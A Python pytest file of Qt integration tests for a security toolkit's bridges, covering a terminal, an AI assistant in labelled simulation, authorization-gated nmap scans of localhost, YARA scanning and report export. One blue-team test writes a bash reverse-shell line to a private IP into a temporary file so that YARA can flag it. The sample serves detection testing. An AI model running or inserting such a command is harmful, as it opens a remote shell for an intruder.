"""Qt-level integration tests for the QML bridges (offscreen platform)."""
import os
import shutil

import pytest

pytest.importorskip("PySide6")
from PySide6.QtCore import QEventLoop, QTimer  # noqa: E402
from PySide6.QtGui import QGuiApplication  # noqa: E402

from backend.core.config import Config  # noqa: E402
from backend.core.database import Database  # noqa: E402


@pytest.fixture(scope="module")
def app():
    return QGuiApplication.instance() or QGuiApplication(["test"])


def wait_for(signal, timeout_ms=15000):
    loop = QEventLoop()
    got = []
    signal.connect(lambda *a: (got.append(a), loop.quit()))
    QTimer.singleShot(timeout_ms, loop.quit)
    loop.exec()
    return got[0] if got else None


@pytest.fixture
def env(app, tmp_path):
    return Config(user_path=tmp_path / "c.yaml"), Database(tmp_path / "t.db")


def test_terminal_bridge_runs_real_shell(env):
    from backend.services.terminal_bridge import TerminalBridge
    cfg, _ = env
    t = TerminalBridge(cfg)
    sid = t.create("/bin/sh", 80, 24)
    assert sid > 0 and t.alive(sid)
    t.write(sid, "echo BRIDGE_$((3*14))\n")
    for _ in range(20):
        if "BRIDGE_42" in t.plainText(sid):
            break
        wait_for(t.sessionUpdated, 500)
    assert "BRIDGE_42" in t.plainText(sid)
    t.write(sid, "exit\n")
    closed = wait_for(t.sessionClosed, 5000)
    assert closed and closed[0] == sid
    t.shutdown()


def test_ai_bridge_async_reply(env):
    from backend.services.monitor_bridge import MonitorBridge
    from backend.services.domain_bridges import AIBridge
    cfg, db = env
    ai = AIBridge(cfg, db, MonitorBridge(cfg, simulation=True))
    ai.ask("analyze this system")
    r = wait_for(ai.reply)
    assert r and "SIMULATION" in r[0]["text"]          # simulation clearly labelled
    ai.ask("enable the firewall")
    r = wait_for(ai.reply)
    assert r[0]["action"]["type"] == "confirm_command"


def test_voice_question_is_answered_through_the_assistant(env, monkeypatch):
    """A recognised utterance goes into the same assistant pipeline as typed text."""
    import threading
    from backend.ai import voice
    from backend.services.monitor_bridge import MonitorBridge
    from backend.services.domain_bridges import AIBridge

    class FakeListener:
        def __init__(self, lang, on_partial, on_final, on_error, argv=None, on_level=None):
            self.lang, self._final, self._partial = lang, on_final, on_partial
            self._level = on_level
            self.running = False
        def start(self):
            self.running = True
            threading.Timer(0.1, lambda: (self._partial("analyze"), self._final("analyze this system"))).start()
        def stop(self):
            self.running = False

    monkeypatch.setattr(voice, "status", lambda lang: {"stt": True, "tts": False, "reason": "", "model": "x", "language": lang})
    monkeypatch.setattr(voice, "Listener", FakeListener)
    cfg, db = env
    ai = AIBridge(cfg, db, MonitorBridge(cfg, simulation=True))
    heard = []
    ai.finalTranscript.connect(heard.append)
    ai.startListening()
    r = wait_for(ai.reply)
    assert heard == ["analyze this system"]
    assert r and r[0]["tool"] == "system_summary"
    ai.setVoiceLanguage("fa")
    assert ai.voiceLanguage == "fa" and cfg.get("ai.voice_language") == "fa"
    ai.shutdown()


def test_pentest_bridge_requires_authorization(env):
    from backend.services.domain_bridges import PentestBridge
    cfg, db = env
    p = PentestBridge(db, cfg)
    assert "authorized" in p.start("nmap-ping", "127.0.0.1", "", "me", "lab test", "yes").lower()
    assert p.history() == []


@pytest.mark.skipif(not shutil.which("nmap"), reason="nmap not installed")
def test_pentest_bridge_authorized_localhost_scan(env):
    from backend.services.domain_bridges import PentestBridge
    cfg, db = env
    p = PentestBridge(db, cfg)
    err = p.start("nmap-ping", "127.0.0.1", "", "QA", "own machine (localhost)", "I AM AUTHORIZED")
    assert err == ""
    done = wait_for(p.finished, 60000)
    assert done is not None
    scan_id, code = done
    assert code == 0
    res = p.result(scan_id)
    assert "Nmap scan report for" in res["output"]
    path = p.exportReport(scan_id, "md")
    assert path.endswith(".md")
    assert p.history()[0]["authorized_by"].startswith("QA")


def test_security_bridge_audit_logs_event(env):
    from backend.services.domain_bridges import SecurityBridge
    _, db = env
    s = SecurityBridge(db)
    wait_for(s.eventsChanged, 20000)
    assert s.checks and s.overall in ("ok", "warning", "critical", "unknown")
    assert any("Security audit" in e["message"] for e in s.events(20))


def test_monitor_bridge_history(env):
    from backend.services.monitor_bridge import MonitorBridge
    cfg, _ = env
    m = MonitorBridge(cfg, simulation=False)
    assert not m.simulated
    assert len(m.cpuHistory) == cfg.get("monitoring.history_points")
    assert m.snapshot["source"] == "live"


@pytest.mark.skipif(not shutil.which("yara"), reason="yara not installed")
def test_blueteam_bridge_runs_job_and_records_it(env, tmp_path):
    from backend.services.domain_bridges import BlueTeamBridge
    cfg, db = env
    (tmp_path / "x.sh").write_text("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
    b = BlueTeamBridge(db)
    assert "terminal" in b.run("chkrootkit", "", "")          # root job refused
    assert b.run("yara-scan", str(tmp_path), "") == ""
    r = wait_for(b.finished, 60000)
    assert r and r[0]["level"] == "warning" and "Reverse_Shell" in r[0]["output"]
    assert any(s["tool"] == "blue:yara-scan" for s in db.scans(10))


@pytest.mark.skipif(not shutil.which("nmap"), reason="nmap not installed")
def test_nmap_scan_stores_structured_results(env):
    import json
    from backend.services.domain_bridges import PentestBridge
    cfg, db = env
    p = PentestBridge(db, cfg)
    assert p.start("nmap-ping", "127.0.0.1", "", "tester", "own machine", "I AM AUTHORIZED") == ""
    sid, code = wait_for(p.finished, 60000)
    data = json.loads(db.scan(sid)["data"])
    assert data["nmap"]["hosts"][0]["address"] == "127.0.0.1"


def test_analysis_bridge_end_to_end(env, tmp_path):
    import json
    from backend.services.domain_bridges import AnalysisBridge
    from backend.analysis import parsers
    from tests.test_analysis import NMAP_XML
    cfg, db = env
    sid = db.add_scan(tool="nmap", profile="nmap-top100", target="10.0.0.5", authorized_by="tester",
                      exit_code=0, duration=1.0, output="", data=json.dumps({"nmap": parsers.parse_nmap_xml(NMAP_XML)}))
    b = AnalysisBridge(db, cfg)
    src = b.sources()
    assert src and src[0]["id"] == sid and src[0]["kind"] == "nmap"
    b.analyze([sid], "", False)
    wait_for(b.changed, 30000)
    r = b.result
    assert r["findings"] and any("telnet" in f["title"].lower() for f in r["findings"])
    for fmt in ("html", "pdf"):
        path = b.exportReport(fmt, "Lab")
        assert not path.startswith("Error") and os.path.getsize(path) > 1000


def test_last_wifi_returns_latest_survey(env):
    import json
    from backend.services.domain_bridges import PentestBridge
    cfg, db = env
    nets = [{"ssid": "A", "security": "Open", "open": True}, {"ssid": "B", "security": "WPA2", "open": False}]
    db.add_scan(tool="wifi", profile="wifi-survey", target="wlan0", authorized_by="x - y", exit_code=0,
                duration=0.0, output="{}", data=json.dumps({"wifi": {"networks": nets}}))
    b = PentestBridge(db, cfg)
    assert [n["ssid"] for n in b.lastWifi()] == ["A", "B"]
